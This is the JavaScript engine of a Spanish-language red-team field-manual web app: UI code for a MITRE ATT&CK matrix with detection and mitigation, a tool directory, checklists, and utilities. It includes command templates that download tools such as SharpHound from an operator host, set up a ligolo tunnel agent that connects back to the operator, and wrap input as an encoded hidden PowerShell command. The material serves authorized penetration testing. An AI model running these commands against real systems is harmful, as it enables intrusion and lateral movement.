/* ==========================================================================
   RED TEAM FIELD MANUAL — Interactive Engine
   ========================================================================== */

(function () {
  "use strict";

  const DEFAULT_VARS = {
    TARGET_IP: "10.10.10.50",
    DC_IP: "10.10.10.10",
    DOMAIN: "corp.local",
    USER: "j.doe",
    PASS: "[CONTRASEÑA_OMITIDA]",
    HASH: "[HASH_OMITIDO]",
    LHOST: "10.10.14.5",
    LPORT: "8443"
  };

  // Solo las preferencias no secretas pueden leerse del almacenamiento.
  const preferenceKeys = ["TARGET_IP", "DC_IP", "DOMAIN", "USER", "LHOST", "LPORT"];
  let fieldVars = loadVars();

  function preferences(vars) {
    return Object.fromEntries(preferenceKeys.map((key) => [
      key, typeof vars[key] === "string" ? vars[key] : DEFAULT_VARS[key]
    ]));
  }

  function loadVars() {
    try {
      const saved = JSON.parse(localStorage.getItem("rt_field_vars") || "null");
      if (!saved || typeof saved !== "object") return { ...DEFAULT_VARS };
      const clean = preferences(saved);
      if ("PASS" in saved || "HASH" in saved) {
        localStorage.setItem("rt_field_vars", JSON.stringify(clean));
      }
      return { ...DEFAULT_VARS, ...clean };
    } catch {
      return { ...DEFAULT_VARS };
    }
  }

  function saveVars(vars) {
    const clean = preferences(vars);
    fieldVars = { ...DEFAULT_VARS, ...clean };
    localStorage.setItem("rt_field_vars", JSON.stringify(clean));
    renderAllCodeTemplates();
    renderToolArsenal();
    updateTransferGenerator();
  }

  /* ------------------------------------------------------------------------
     THEME TOGGLE
     ------------------------------------------------------------------------ */
  const themeBtn = document.getElementById("themeToggle");
  const savedTheme = localStorage.getItem("rt_theme") || "dark";
  if (savedTheme === "light") {
    document.documentElement.setAttribute("data-theme", "light");
    if (themeBtn) themeBtn.textContent = "🌙 Modo Oscuro";
  }

  if (themeBtn) {
    themeBtn.addEventListener("click", () => {
      const isLight = document.documentElement.getAttribute("data-theme") === "light";
      if (isLight) {
        document.documentElement.removeAttribute("data-theme");
        localStorage.setItem("rt_theme", "dark");
        themeBtn.textContent = "☀️ Modo Claro";
      } else {
        document.documentElement.setAttribute("data-theme", "light");
        localStorage.setItem("rt_theme", "light");
        themeBtn.textContent = "🌙 Modo Oscuro";
      }
    });
  }

  /* ------------------------------------------------------------------------
     MOBILE SIDEBAR
     ------------------------------------------------------------------------ */
  const sidebar = document.getElementById("sidebar");
  const mobileMenuBtn = document.getElementById("mobileMenuBtn");
  if (mobileMenuBtn && sidebar) {
    mobileMenuBtn.addEventListener("click", () => {
      sidebar.classList.toggle("open");
    });
    sidebar.querySelectorAll("a.nav-link").forEach((link) => {
      link.addEventListener("click", () => {
        if (window.innerWidth <= 960) sidebar.classList.remove("open");
      });
    });
  }

  /* ------------------------------------------------------------------------
     FIELD VARIABLES SUBSTITUTION & CODE BLOCKS
     ------------------------------------------------------------------------ */
  function substituteVars(template) {
    return template.replace(/\{\{([A-Z0-9_]+)\}\}/g, (_, key) => {
      return fieldVars[key] !== undefined && fieldVars[key] !== ""
        ? fieldVars[key]
        : `{{${key}}}`;
    });
  }

  function escapeHtml(str) {
    return str
      .replace(/&/g, "&amp;")
      .replace(/</g, "&lt;")
      .replace(/>/g, "&gt;");
  }

  function highlightTemplateHtml(template) {
    const lines = template.split("\n");
    return lines
      .map((line) => {
        const trimmed = line.trim();
        if (trimmed.startsWith("#") || trimmed.startsWith("//") || trimmed.startsWith("<!--")) {
          return `<span class="code-comment">${escapeHtml(substituteVars(line))}</span>`;
        }
        // Replace placeholders with highlighted spans
        const parts = line.split(/(\{\{[A-Z0-9_]+\}\})/g);
        return parts
          .map((part) => {
            const match = part.match(/^\{\{([A-Z0-9_]+)\}\}$/);
            if (match) {
              const key = match[1];
              const val = fieldVars[key] || part;
              return `<span class="code-var" title="Variable: ${key}">${escapeHtml(val)}</span>`;
            }
            return escapeHtml(part);
          })
          .join("");
      })
      .join("\n");
  }

  function initCodeTemplates() {
    document.querySelectorAll("pre.code-block").forEach((pre) => {
      if (!pre.dataset.template) {
        pre.dataset.template = pre.textContent.trim();
      }
    });
    renderAllCodeTemplates();
  }

  function renderAllCodeTemplates() {
    document.querySelectorAll("pre.code-block").forEach((pre) => {
      const tpl = pre.dataset.template || "";
      pre.innerHTML = highlightTemplateHtml(tpl);
      pre.dataset.resolved = substituteVars(tpl);
    });
  }

  // Copy button delegation
  document.addEventListener("click", (e) => {
    const btn = e.target.closest(".copy-btn");
    if (!btn) return;
    const card = btn.closest(".code-card, .tool-card, .utility-panel");
    if (!card) return;
    const target = card.querySelector("pre.code-block, .tool-cmd, #transferOutput, #encoderOutput");
    if (!target) return;
    const text = target.dataset.resolved || target.textContent;
    navigator.clipboard.writeText(text).then(() => {
      const orig = btn.textContent;
      btn.textContent = "✓ Copiado";
      btn.classList.add("copied");
      setTimeout(() => {
        btn.textContent = orig;
        btn.classList.remove("copied");
      }, 1500);
    });
  });

  /* ------------------------------------------------------------------------
     FIELD VARS MODAL
     ------------------------------------------------------------------------ */
  const varsModal = document.getElementById("varsModal");
  const openVarsBtn = document.getElementById("openVarsBtn");
  const closeVarsBtn = document.getElementById("closeVarsBtn");
  const applyVarsBtn = document.getElementById("applyVarsBtn");
  const resetVarsBtn = document.getElementById("resetVarsBtn");

  function syncVarsInputs() {
    preferenceKeys.forEach((k) => {
      const el = document.getElementById(`var_${k}`);
      if (el) el.value = fieldVars[k] || "";
    });
  }

  if (openVarsBtn && varsModal) {
    openVarsBtn.addEventListener("click", () => {
      syncVarsInputs();
      varsModal.classList.add("open");
    });
  }
  if (closeVarsBtn && varsModal) {
    closeVarsBtn.addEventListener("click", () => varsModal.classList.remove("open"));
  }
  if (applyVarsBtn && varsModal) {
    applyVarsBtn.addEventListener("click", () => {
      const updated = {};
      preferenceKeys.forEach((k) => {
        const el = document.getElementById(`var_${k}`);
        updated[k] = el ? el.value.trim() : DEFAULT_VARS[k];
      });
      saveVars(updated);
      varsModal.classList.remove("open");
    });
  }
  if (resetVarsBtn) {
    resetVarsBtn.addEventListener("click", () => {
      saveVars({ ...DEFAULT_VARS });
      syncVarsInputs();
    });
  }

  /* ------------------------------------------------------------------------
     TABS ENGINE
     ------------------------------------------------------------------------ */
  document.querySelectorAll(".tabs-container").forEach((container) => {
    const buttons = container.querySelectorAll(":scope > .tabs-bar .tab-btn");
    const panels = container.querySelectorAll(":scope > .tab-panel");
    buttons.forEach((btn) => {
      btn.addEventListener("click", () => {
        const targetId = btn.dataset.tab;
        buttons.forEach((b) => b.classList.toggle("active", b === btn));
        panels.forEach((p) => p.classList.toggle("active", p.id === targetId));
      });
    });
  });

  /* ------------------------------------------------------------------------
     PHASES ACCORDION
     ------------------------------------------------------------------------ */
  document.querySelectorAll(".phase-trigger").forEach((trigger) => {
    trigger.addEventListener("click", () => {
      trigger.closest(".phase-item").classList.toggle("open");
    });
  });

  const expandAllPhases = document.getElementById("expandAllPhases");
  const collapseAllPhases = document.getElementById("collapseAllPhases");
  if (expandAllPhases) {
    expandAllPhases.addEventListener("click", () => {
      document.querySelectorAll(".phase-item").forEach((p) => p.classList.add("open"));
    });
  }
  if (collapseAllPhases) {
    collapseAllPhases.addEventListener("click", () => {
      document.querySelectorAll(".phase-item").forEach((p) => p.classList.remove("open"));
    });
  }

  /* ------------------------------------------------------------------------
     MITRE ATT&CK INTERACTIVE MATRIX
     ------------------------------------------------------------------------ */
  function renderMitreMatrix() {
    const grid = document.getElementById("mitreGrid");
    const detail = document.getElementById("mitreDetail");
    const tactics = window.RT_DATA?.mitreTactics;
    if (!grid || !detail || !tactics?.length) return;

    const cards = tactics.map((tactic, index) => {
      const card = document.createElement("button");
      card.type = "button";
      card.id = "mitre-" + tactic.id;
      card.className = "mitre-card";
      card.setAttribute("aria-controls", detail.id);
      card.innerHTML = `
        <span class="mitre-id">${tactic.id}</span>
        <span class="mitre-name" lang="en">${escapeHtml(tactic.name)}</span>
        <span class="mitre-es">${escapeHtml(tactic.es)}</span>`;
      card.addEventListener("click", () => select(index));
      return card;
    });
    grid.replaceChildren(...cards);

    function select(index, focus = true) {
      cards.forEach((card, i) => {
        card.classList.toggle("selected", index === i);
        card.setAttribute("aria-pressed", String(index === i));
      });
      const tactic = tactics[index];
      const list = (items) => items.map((item) => `<li>${escapeHtml(item)}</li>`).join("");
      const ref = (path, id) => `<a href="https://attack.mitre.org/${path}/${id}/" aria-label="Consultar ${id} en MITRE ATT&amp;CK">${id}</a>`;
      const controls = tactic.controls.map((id) => ref("mitigations", id)).join(" · ");
      detail.innerHTML = `
        <div class="mitre-heading">
          <h3 id="mitreTitle">${escapeHtml(tactic.es)} <span lang="en">${escapeHtml(tactic.name)}</span></h3>
          ${ref("tactics", tactic.id)}
        </div>
        <p><strong>Ejemplo</strong> · ${escapeHtml(tactic.technique)}</p>
        <p><strong>Fuentes de datos</strong> · ${escapeHtml(tactic.sources)}</p>
        <div class="mitre-measures">
          <div>
            <h4>Detección</h4>
            <ul>${list(tactic.detection)}</ul>
            <p>Estrategia de MITRE · ${ref("detectionstrategies", tactic.strategy)}</p>
          </div>
          <div>
            <h4>Mitigación</h4>
            <ul>${list(tactic.mitigation)}</ul>
            <p>${controls ? "Controles de MITRE · " + controls : "MITRE no asigna una mitigación preventiva específica a T1069. Estas medidas reducen la exposición."}</p>
          </div>
        </div>
        <div class="mitre-nav">
          <button type="button" class="icon-btn" data-step="-1" aria-label="Táctica anterior">← Anterior</button>
          <button type="button" class="icon-btn" data-grid>Ver matriz</button>
          <button type="button" class="icon-btn" data-step="1" aria-label="Táctica siguiente">Siguiente →</button>
        </div>`;
      detail.querySelectorAll("[data-step]").forEach((btn) => {
        btn.addEventListener("click", () => select((index + Number(btn.dataset.step) + cards.length) % cards.length));
      });
      detail.querySelector("[data-grid]").addEventListener("click", () => {
        cards[index].focus({ preventScroll: true });
        cards[index].scrollIntoView({ block: "center" });
      });
      if (focus) {
        detail.focus({ preventScroll: true });
        detail.scrollIntoView({ block: "start" });
      }
    }

    select(0, false);
  }

  /* ------------------------------------------------------------------------
     TOOL ARSENAL DIRECTORY
     ------------------------------------------------------------------------ */
  let activeToolCat = "Todos";

  function renderToolFilters() {
    const bar = document.getElementById("toolCategoryBar");
    if (!bar || !window.RT_DATA) return;
    const cats = ["Todos", ...new Set(window.RT_DATA.tools.map((t) => t.category))];
    bar.innerHTML = "";
    cats.forEach((cat) => {
      const btn = document.createElement("button");
      btn.className = "tab-btn" + (cat === activeToolCat ? " active" : "");
      btn.textContent = cat;
      btn.addEventListener("click", () => {
        activeToolCat = cat;
        bar.querySelectorAll(".tab-btn").forEach((b) => b.classList.toggle("active", b === btn));
        renderToolArsenal();
      });
      bar.appendChild(btn);
    });
  }

  function renderToolArsenal() {
    const grid = document.getElementById("toolArsenalGrid");
    const searchEl = document.getElementById("toolSearchInput");
    if (!grid || !window.RT_DATA) return;
    const query = (searchEl ? searchEl.value : "").trim().toLowerCase();

    const filtered = window.RT_DATA.tools.filter((t) => {
      const matchesCat = activeToolCat === "Todos" || t.category === activeToolCat;
      const matchesQuery =
        !query ||
        t.name.toLowerCase().includes(query) ||
        t.desc.toLowerCase().includes(query) ||
        t.category.toLowerCase().includes(query) ||
        t.cmd.toLowerCase().includes(query);
      return matchesCat && matchesQuery;
    });

    if (filtered.length === 0) {
      grid.innerHTML = `<p style="color:var(--text-muted);">No se encontraron herramientas para "${escapeHtml(query)}".</p>`;
      return;
    }

    grid.innerHTML = filtered
      .map((t) => {
        const resolvedCmd = substituteVars(t.cmd);
        const noiseBadge =
          t.noise.includes("Alto")
            ? "badge-red"
            : t.noise.includes("Bajo") || t.noise.includes("Pasivo") || t.noise.includes("Offline")
            ? "badge-emerald"
            : "badge-amber";
        return `
        <div class="tool-card">
          <div>
            <div class="card-header">
              <h4 class="card-title" style="margin:0">${escapeHtml(t.name)}</h4>
              <span class="badge ${noiseBadge}">Ruido: ${escapeHtml(t.noise)}</span>
            </div>
            <div style="display:flex;gap:6px;flex-wrap:wrap;margin-bottom:8px;">
              <span class="badge badge-cyan">${escapeHtml(t.category)}</span>
              <span class="badge badge-purple">${escapeHtml(t.platform)}</span>
            </div>
            <p style="font-size:0.85rem;color:var(--text-secondary);margin:0 0 10px;">${escapeHtml(t.desc)}</p>
          </div>
          <div>
            <div style="display:flex;justify-content:space-between;align-items:center;margin-bottom:4px;">
              <span style="font-family:var(--font-mono);font-size:0.7rem;color:var(--text-muted);">COMANDO BASE</span>
              <button class="copy-btn" type="button">Copiar</button>
            </div>
            <div class="tool-cmd" data-resolved="${escapeHtml(resolvedCmd)}">${escapeHtml(resolvedCmd)}</div>
          </div>
        </div>
      `;
      })
      .join("");
  }

  const toolSearchInput = document.getElementById("toolSearchInput");
  if (toolSearchInput) {
    toolSearchInput.addEventListener("input", renderToolArsenal);
  }

  /* ------------------------------------------------------------------------
     REFERENCE MATRICES (PORTS, HASHCAT, EVENT IDS)
     ------------------------------------------------------------------------ */
  function renderMatrices() {
    if (!window.RT_DATA) return;

    const portsBody = document.getElementById("portsTableBody");
    if (portsBody) {
      portsBody.innerHTML = window.RT_DATA.ports
        .map(
          (p) => `<tr>
            <td><code>${escapeHtml(p.port)}</code></td>
            <td><strong>${escapeHtml(p.service)}</strong></td>
            <td>${escapeHtml(p.focus)}</td>
          </tr>`
        )
        .join("");
    }

    const hashBody = document.getElementById("hashcatTableBody");
    if (hashBody) {
      hashBody.innerHTML = window.RT_DATA.hashcatModes
        .map(
          (h) => `<tr>
            <td><code>-m ${escapeHtml(h.mode)}</code></td>
            <td><strong>${escapeHtml(h.name)}</strong></td>
            <td><code>${escapeHtml(h.example)}</code></td>
            <td>${escapeHtml(h.source)}</td>
          </tr>`
        )
        .join("");
    }

    const eventsBody = document.getElementById("eventsTableBody");
    if (eventsBody) {
      eventsBody.innerHTML = window.RT_DATA.eventIds
        .map(
          (ev) => `<tr>
            <td><code>${escapeHtml(ev.id)}</code></td>
            <td><strong>${escapeHtml(ev.source)}</strong></td>
            <td>${escapeHtml(ev.desc)}</td>
          </tr>`
        )
        .join("");
    }

    const opsecBody = document.getElementById("opsecMatrixBody");
    if (opsecBody && window.RT_DATA.opsecMatrix) {
      opsecBody.innerHTML = window.RT_DATA.opsecMatrix
        .map((o) => {
          const cls = o.noise.includes("Muy Alto")
            ? "noise-critical"
            : o.noise.includes("Alto")
            ? "noise-high"
            : o.noise.includes("Medio")
            ? "noise-med"
            : "noise-low";
          return `<tr>
            <td><strong>${escapeHtml(o.action)}</strong></td>
            <td><span class="noise-pill ${cls}">${escapeHtml(o.noise)}</span></td>
            <td>${escapeHtml(o.telemetry)}</td>
            <td>${escapeHtml(o.opsec)}</td>
          </tr>`;
        })
        .join("");
    }

    const coercionBody = document.getElementById("coercionTableBody");
    if (coercionBody && window.RT_DATA.coercion) {
      coercionBody.innerHTML = window.RT_DATA.coercion
        .map(
          (c) => `<tr>
            <td><strong>${escapeHtml(c.name)}</strong></td>
            <td><code>${escapeHtml(c.proto)}</code></td>
            <td>${escapeHtml(c.trigger)}</td>
            <td>${escapeHtml(c.use)}</td>
          </tr>`
        )
        .join("");
    }
  }

  /* ------------------------------------------------------------------------
     INTERACTIVE CHECKLISTS
     ------------------------------------------------------------------------ */
  function loadChecklistState() {
    try {
      return JSON.parse(localStorage.getItem("rt_checklist") || "{}");
    } catch {
      return {};
    }
  }

  function renderChecklists() {
    const container = document.getElementById("checklistContainer");
    const progressBar = document.getElementById("checklistProgressBar");
    const progressLabel = document.getElementById("checklistProgressLabel");
    if (!container || !window.RT_DATA) return;

    const state = loadChecklistState();
    let total = 0;
    let checked = 0;

    container.innerHTML = window.RT_DATA.checklists
      .map((grp) => {
        const itemsHtml = grp.items
          .map((item) => {
            total++;
            const isDone = !!state[item.id];
            if (isDone) checked++;
            return `
            <label class="check-item ${isDone ? "done" : ""}">
              <input type="checkbox" data-check-id="${item.id}" ${isDone ? "checked" : ""} />
              <span style="font-size:0.88rem;">${escapeHtml(item.text)}</span>
            </label>
          `;
          })
          .join("");
        return `
          <div style="margin-bottom:18px;">
            <h4 style="margin:0 0 8px;color:var(--accent-cyan);font-family:var(--font-mono);font-size:0.85rem;">${escapeHtml(grp.group)}</h4>
            ${itemsHtml}
          </div>
        `;
      })
      .join("");

    const pct = total ? Math.round((checked / total) * 100) : 0;
    if (progressBar) progressBar.style.width = `${pct}%`;
    if (progressLabel) progressLabel.textContent = `${checked} / ${total} completados (${pct}%)`;
  }

  document.addEventListener("change", (e) => {
    const cb = e.target.closest("input[data-check-id]");
    if (!cb) return;
    const state = loadChecklistState();
    state[cb.dataset.checkId] = cb.checked;
    localStorage.setItem("rt_checklist", JSON.stringify(state));
    renderChecklists();
  });

  const resetChecklistBtn = document.getElementById("resetChecklistBtn");
  if (resetChecklistBtn) {
    resetChecklistBtn.addEventListener("click", () => {
      localStorage.removeItem("rt_checklist");
      renderChecklists();
    });
  }

  /* ------------------------------------------------------------------------
     UTILITY 1: AUTHORIZED FILE TRANSFER & SERVER COMMAND GENERATOR
     ------------------------------------------------------------------------ */
  const transferType = document.getElementById("transferType");
  const transferFile = document.getElementById("transferFile");
  const transferDest = document.getElementById("transferDest");
  const transferOutput = document.getElementById("transferOutput");

  function updateTransferGenerator() {
    if (!transferType || !transferOutput) return;
    const type = transferType.value;
    const file = (transferFile ? transferFile.value.trim() : "") || "SharpHound.exe";
    const dest = (transferDest ? transferDest.value.trim() : "") || "/tmp/" + file;
    const host = fieldVars.LHOST;
    const port = fieldVars.LPORT;

    const map = {
      py_http: `# En máquina del operador (servir carpeta actual):\npython3 -m http.server ${port} --bind 0.0.0.0`,
      impacket_smb: `# En máquina del operador (compartir carpeta actual vía SMBv2):\nimpacket-smbserver share . -smb2support -username ${fieldVars.USER} -password '${fieldVars.PASS}'\n\n# En Windows autorizado (montar y verificar):\nnet use Z: \\\\${host}\\share /user:${fieldVars.USER} '${fieldVars.PASS}'`,
      curl_dl: `# Descarga y verificación SHA256 en Linux/Windows:\ncurl -fsSL http://${host}:${port}/${file} -o ${dest} && sha256sum ${dest}`,
      ps_iwr: `# PowerShell Invoke-WebRequest:\nInvoke-WebRequest -Uri "http://${host}:${port}/${file}" -OutFile "${dest}"\nGet-FileHash "${dest}" -Algorithm SHA256`,
      scp_up: `# Transferencia cifrada vía SSH (SCP / Rsync):\nscp ${file} ${fieldVars.USER}@${fieldVars.TARGET_IP}:${dest}\nrsync -avz -e ssh ${file} ${fieldVars.USER}@${fieldVars.TARGET_IP}:${dest}`,
      ligolo_cmd: `# Operador (crear interfaz TUN y levantar proxy):\nsudo ip tuntap add user $USER mode tun ligolo\nsudo ip link set ligolo up\n./proxy -selfcert -laddr 0.0.0.0:11601\n\n# Agente en equipo salto autorizado:\n./agent -connect ${host}:11601 -ignore-cert`
    };

    const txt = map[type] || "";
    transferOutput.textContent = txt;
    transferOutput.dataset.resolved = txt;
  }

  [transferType, transferFile, transferDest].forEach((el) => {
    if (el) el.addEventListener("input", updateTransferGenerator);
  });

  /* ------------------------------------------------------------------------
     UTILITY 2: TACTICAL ENCODER / DECODER & OFFLINE JWT INSPECTOR
     ------------------------------------------------------------------------ */
  const encMode = document.getElementById("encoderMode");
  const encInput = document.getElementById("encoderInput");
  const encOutput = document.getElementById("encoderOutput");

  function utf8ToBase64(str) {
    const bytes = new TextEncoder().encode(str);
    let bin = "";
    bytes.forEach((b) => (bin += String.fromCharCode(b)));
    return btoa(bin);
  }

  function base64ToUtf8(b64) {
    const bin = atob(b64.trim());
    const bytes = new Uint8Array(bin.length);
    for (let i = 0; i < bin.length; i++) bytes[i] = bin.charCodeAt(i);
    return new TextDecoder().decode(bytes);
  }

  function utf16LeBase64(str) {
    const buf = new Uint8Array(str.length * 2);
    for (let i = 0; i < str.length; i++) {
      const code = str.charCodeAt(i);
      buf[i * 2] = code & 0xff;
      buf[i * 2 + 1] = (code >> 8) & 0xff;
    }
    let bin = "";
    buf.forEach((b) => (bin += String.fromCharCode(b)));
    return btoa(bin);
  }

  function decodeJwtOffline(token) {
    const parts = token.trim().split(".");
    if (parts.length < 2) throw new Error("Formato JWT inválido (se esperan 3 segmentos separados por '.')");
    const padB64Url = (s) => {
      s = s.replace(/-/g, "+").replace(/_/g, "/");
      while (s.length % 4) s += "=";
      return s;
    };
    const header = JSON.parse(base64ToUtf8(padB64Url(parts[0])));
    const payload = JSON.parse(base64ToUtf8(padB64Url(parts[1])));
    let timing = "";
    if (payload.exp) {
      const expDate = new Date(payload.exp * 1000);
      timing += `\n[exp] ${expDate.toISOString()} (fecha declarada, sin verificar)`;
    }
    if (payload.iat) {
      timing += `\n[iat] ${new Date(payload.iat * 1000).toISOString()}`;
    }
    return `DATOS SIN VERIFICAR\n=== HEADER ===\n${JSON.stringify(header, null, 2)}\n\n=== PAYLOAD ===\n${JSON.stringify(payload, null, 2)}${timing ? "\n\n=== TIMESTAMPS ===" + timing : ""}`;
  }

  function runEncoder() {
    if (!encMode || !encInput || !encOutput) return;
    const mode = encMode.value;
    const val = encInput.value;
    if (!val) {
      encOutput.textContent = "// Escribe texto, comando o token arriba...";
      return;
    }
    try {
      let res = "";
      switch (mode) {
        case "b64_enc":
          res = utf8ToBase64(val);
          break;
        case "b64_dec":
          res = base64ToUtf8(val);
          break;
        case "ps_enc":
          res = `powershell.exe -NoP -NonI -EncodedCommand ${utf16LeBase64(val)}`;
          break;
        case "url_enc":
          res = encodeURIComponent(val);
          break;
        case "url_dec":
          res = decodeURIComponent(val);
          break;
        case "hex_enc":
          res = Array.from(new TextEncoder().encode(val))
            .map((b) => b.toString(16).padStart(2, "0"))
            .join("");
          break;
        case "jwt_dec":
          res = decodeJwtOffline(val);
          break;
      }
      encOutput.textContent = res;
      encOutput.dataset.resolved = res;
    } catch (err) {
      encOutput.textContent = `Error: ${err.message}`;
    }
  }

  if (encMode) encMode.addEventListener("change", runEncoder);
  if (encInput) encInput.addEventListener("input", runEncoder);

  /* ------------------------------------------------------------------------
     UTILITY 3: CIDR SUBNET CALCULATOR
     ------------------------------------------------------------------------ */
  const cidrInput = document.getElementById("cidrInput");
  const cidrOutput = document.getElementById("cidrOutput");

  function calcCidr() {
    if (!cidrInput || !cidrOutput) return;
    const raw = cidrInput.value.trim();
    const match = raw.match(/^(\d{1,3})\.(\d{1,3})\.(\d{1,3})\.(\d{1,3})\/(\d{1,2})$/);
    if (!match) {
      cidrOutput.textContent = "Formato esperado: 10.10.10.0/24";
      return;
    }
    const octs = [1, 2, 3, 4].map((i) => Number(match[i]));
    const prefix = Number(match[5]);
    if (octs.some((o) => o > 255) || prefix > 32) {
      cidrOutput.textContent = "IP o máscara fuera de rango.";
      return;
    }
    const ipInt = ((octs[0] << 24) | (octs[1] << 16) | (octs[2] << 8) | octs[3]) >>> 0;
    const mask = prefix === 0 ? 0 : (~0 << (32 - prefix)) >>> 0;
    const net = (ipInt & mask) >>> 0;
    const bcast = (net | (~mask >>> 0)) >>> 0;
    const total = Math.pow(2, 32 - prefix);
    const usable = prefix >= 31 ? total : Math.max(0, total - 2);
    const toIp = (n) => [(n >>> 24) & 255, (n >>> 16) & 255, (n >>> 8) & 255, n & 255].join(".");

    cidrOutput.textContent =
      `Red:       ${toIp(net)}/${prefix}\n` +
      `Máscara:   ${toIp(mask)}\n` +
      `Broadcast: ${toIp(bcast)}\n` +
      `Rango útil:${prefix >= 31 ? toIp(net) + " - " + toIp(bcast) : toIp(net + 1) + " - " + toIp(bcast - 1)}\n` +
      `Hosts:     ${usable.toLocaleString()} utilizables (${total.toLocaleString()} totales)`;
  }

  if (cidrInput) {
    cidrInput.addEventListener("input", calcCidr);
    calcCidr();
  }

  /* ------------------------------------------------------------------------
     GLOBAL COMMAND PALETTE (CTRL+K)
     ------------------------------------------------------------------------ */
  const searchModal = document.getElementById("searchModal");
  const openSearchBtn = document.getElementById("openSearchBtn");
  const closeSearchBtn = document.getElementById("closeSearchBtn");
  const globalSearchInput = document.getElementById("globalSearchInput");
  const globalSearchResults = document.getElementById("globalSearchResults");

  function buildSearchIndex() {
    const items = [];
    document.querySelectorAll("section.guide-section").forEach((sec) => {
      const h2 = sec.querySelector("h2");
      items.push({
        type: "Sección",
        title: h2 ? h2.textContent : sec.id,
        desc: sec.querySelector("p")?.textContent.slice(0, 120) || "",
        targetId: sec.id
      });
    });
    document.querySelectorAll("h3[id]:not(#mitreTitle)").forEach((h3) => {
      items.push({
        type: "Subsección",
        title: h3.textContent.trim(),
        desc: h3.closest("section")?.querySelector("h2")?.textContent || "Ir a la subsección",
        targetId: h3.id
      });
    });
    if (window.RT_DATA) {
      window.RT_DATA.mitreTactics.forEach((m) => {
        items.push({
          type: "MITRE",
          title: `${m.id} — ${m.name} (${m.es})`,
          desc: [m.technique, m.strategy, ...m.controls].join(" · "),
          keywords: [m.sources, ...m.detection, ...m.mitigation].join(" "),
          targetId: "mitre-" + m.id
        });
      });
      window.RT_DATA.tools.forEach((t) => {
        items.push({
          type: "Herramienta",
          title: `${t.name} [${t.category}]`,
          desc: t.cmd,
          targetId: "sec-arsenal"
        });
      });
      window.RT_DATA.ports.forEach((p) => {
        items.push({
          type: "Puerto",
          title: `${p.port} (${p.service})`,
          desc: p.focus,
          targetId: "sec-matrices"
        });
      });
      window.RT_DATA.hashcatModes.forEach((h) => {
        items.push({
          type: "Hashcat",
          title: `-m ${h.mode} · ${h.name}`,
          desc: h.source,
          targetId: "sec-matrices"
        });
      });
    }
    return items;
  }

  let searchIndex = [];

  function openSearch() {
    if (!searchModal) return;
    if (!searchIndex.length) searchIndex = buildSearchIndex();
    searchModal.classList.add("open");
    if (globalSearchInput) {
      globalSearchInput.value = "";
      renderSearchResults("");
      setTimeout(() => globalSearchInput.focus(), 40);
    }
  }

  function closeSearch() {
    if (searchModal) searchModal.classList.remove("open");
  }

  function renderSearchResults(q) {
    if (!globalSearchResults) return;
    const query = q.trim().toLowerCase();
    const matches = (query
      ? searchIndex.filter(
          (it) =>
            it.title.toLowerCase().includes(query) ||
            it.desc.toLowerCase().includes(query) ||
            it.type.toLowerCase().includes(query) ||
            it.keywords?.toLowerCase().includes(query)
        )
      : searchIndex.slice(0, 10)
    ).slice(0, 20);

    if (!matches.length) {
      globalSearchResults.innerHTML = `<p style="color:var(--text-muted);font-size:0.9rem;">Sin resultados para "${escapeHtml(q)}".</p>`;
      return;
    }

    globalSearchResults.innerHTML = matches
      .map(
        (m) => `
      <div class="search-result-item" data-jump="${escapeHtml(m.targetId)}" ${m.type === "MITRE" ? 'role="button" tabindex="0"' : ""}>
        <div style="min-width:0;">
          <div style="font-weight:600;font-size:0.92rem;color:var(--text-primary);">${escapeHtml(m.title)}</div>
          <div style="font-size:0.78rem;color:var(--text-secondary);white-space:nowrap;overflow:hidden;text-overflow:ellipsis;">${escapeHtml(m.desc)}</div>
        </div>
        <span class="badge badge-cyan">${escapeHtml(m.type)}</span>
      </div>
    `
      )
      .join("");
  }

  if (openSearchBtn) openSearchBtn.addEventListener("click", openSearch);
  if (closeSearchBtn) closeSearchBtn.addEventListener("click", closeSearch);
  if (globalSearchInput) {
    globalSearchInput.addEventListener("input", (e) => renderSearchResults(e.target.value));
  }
  if (globalSearchResults) {
    globalSearchResults.addEventListener("keydown", (e) => {
      if (e.target.matches('[data-jump^="mitre-"]') && (e.key === "Enter" || e.key === " ")) {
        e.preventDefault();
        e.target.click();
      }
    });
    globalSearchResults.addEventListener("click", (e) => {
      const item = e.target.closest("[data-jump]");
      if (!item) return;
      const target = document.getElementById(item.dataset.jump);
      closeSearch();
      if (target?.classList.contains("mitre-card")) {
        target.click();
        return;
      }
      if (target) {
        target.scrollIntoView({ behavior: "smooth" });
        target.classList.remove("highlight-flash");
        void target.offsetWidth;
        target.classList.add("highlight-flash");
      }
    });
  }

  // Close modals on backdrop click or ESC; Ctrl+K opens search
  document.addEventListener("keydown", (e) => {
    if ((e.ctrlKey || e.metaKey) && e.key.toLowerCase() === "k") {
      e.preventDefault();
      openSearch();
    } else if (e.key === "Escape") {
      closeSearch();
      if (varsModal) varsModal.classList.remove("open");
    }
  });

  [searchModal, varsModal].forEach((m) => {
    if (!m) return;
    m.addEventListener("click", (e) => {
      if (e.target === m) m.classList.remove("open");
    });
  });

  /* ------------------------------------------------------------------------
     SCROLLSPY FOR SIDEBAR NAVIGATION
     ------------------------------------------------------------------------ */
  function initScrollSpy() {
    const sections = document.querySelectorAll("section.guide-section");
    const links = document.querySelectorAll(".sidebar .nav-link");
    if (!sections.length || !links.length) return;

    const observer = new IntersectionObserver(
      (entries) => {
        entries.forEach((entry) => {
          if (entry.isIntersecting) {
            const id = entry.target.id;
            links.forEach((l) => {
              l.classList.toggle("active", l.getAttribute("href") === `#${id}`);
            });
          }
        });
      },
      { rootMargin: "-20% 0px -70% 0px", threshold: 0 }
    );

    sections.forEach((s) => observer.observe(s));
  }

  /* ------------------------------------------------------------------------
     INIT ALL
     ------------------------------------------------------------------------ */
  initCodeTemplates();
  renderMitreMatrix();
  renderToolFilters();
  renderToolArsenal();
  renderMatrices();
  renderChecklists();
  updateTransferGenerator();
  initScrollSpy();
})();
